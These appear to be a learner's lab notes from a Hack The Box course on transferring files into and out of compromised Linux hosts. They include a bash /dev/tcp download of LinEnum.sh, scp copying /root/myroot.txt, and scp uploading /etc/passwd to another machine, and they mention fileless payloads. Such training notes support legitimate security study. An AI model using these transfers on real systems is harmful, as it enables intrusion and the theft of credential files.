---
id: 03a78f40-a19f-433d-a28f-65cd012abdf3
created: 2026-04-27T15:14:57
---

# TOC
- [[#Download Operations|Download Operations]]
  - [[#Base64 Encoding / Decoding|Base64 Encoding / Decoding]]
  - [[#Fileless attacks|Fileless attacks]]
  - [[#Down with python|Down with python]]
  - [[#Download with Bash (/dev/tcp)|Download with Bash (/dev/tcp)]]
  - [[#SSH|SSH]]
- [[#Upload Operations|Upload Operations]]
  - [[#uploadserver for HTTPS|uploadserver for HTTPS]]
  - [[#Alternative FT Methods|Alternative FT Methods]]
  - [[#SCP Upload|SCP Upload]]
- [[#LAB|LAB]]
  - [[#TODO Q) Download the file flag.txt from the web root using Python from the Pwnbox. Submit the contents of the file as your answer.|Q) Download the file flag.txt from the web root using Python from the Pwnbox. Submit the contents of the file as your answer.]]
  - [[#Use gunzip -S .zip|Use gunzip -S .zip]]

# Download Operations
## Base64 Encoding / Decoding
doesnt require net.

> encode file to base64 str, copy content and perform reverse operation

### Decode
```bash
base64 -d # decodes hash
```

## Fileless attacks
- Note taken on [2026-04-27 Mon 19:07]  
  %% Some payloads such as mkfifo write files to disk. Keep in mind that while the execution of the payload may be fileless when you use a pipe, depending on the payload chosen it may create temporary files on the OS. %%

Most linux tools can replicate fileless operations (because of how [pipes work](https://www.geeksforgeeks.org/linux-unix/piping-in-unix-or-linux/))

## Down with python
- requests

## Download with Bash (/dev/tcp)
+ bash -v >= 2.04 (compiled c --enable-net-redirections)

```bash
# connect target webserver
biscuitrescue@htb[/htb]$ exec 3<>/dev/tcp/10.10.10.32/80
# HTTP GET req
biscuitrescue@htb[/htb]$ echo -e "GET /LinEnum.sh HTTP/1.1\n\n">&3
# Print final response
biscuitrescue@htb[/htb]$ cat <&3
```

## SSH
- Impl comes c `SCP` (secure copy) util for remote file transfer
- similar to cp but need to specify `username, remote IP/DNS, user creds`

### Checking for SSH Listening port
`netstat -lnp`

### down using SCP
```bash
biscuitrescue@htb[/htb]$ scp plaintext@192.168.49.128:/root/myroot.txt .
```

# Upload Operations
- `uploadserver` -> extended module of `HTTP.Server`

## uploadserver for HTTPS
### create self signed cert
1. create self signed cert
2. start
3. upload multiple files

## Alternative FT Methods
1. py -> `python3 -m http.server`
2. py2 -> `python2.7 -m SimpleHTTPServer`
3. php -> `php -S 0.0.0.0:8000`
4. ruby -> `ruby -run -ehttpd . -p8000`

+ then wget

## SCP Upload
if ssh -> scp to upload files
```bash
biscuitrescue@htb[/htb]$ scp /etc/passwd htb-student@10.129.86.90:/home/htb-student/
```


# LAB
## TODO Q) Download the file flag.txt from the web root using Python from the Pwnbox. Submit the contents of the file as your answer.
- wget http://10.129.234.168/flag.txt
- how to w python

## Use gunzip -S .zip
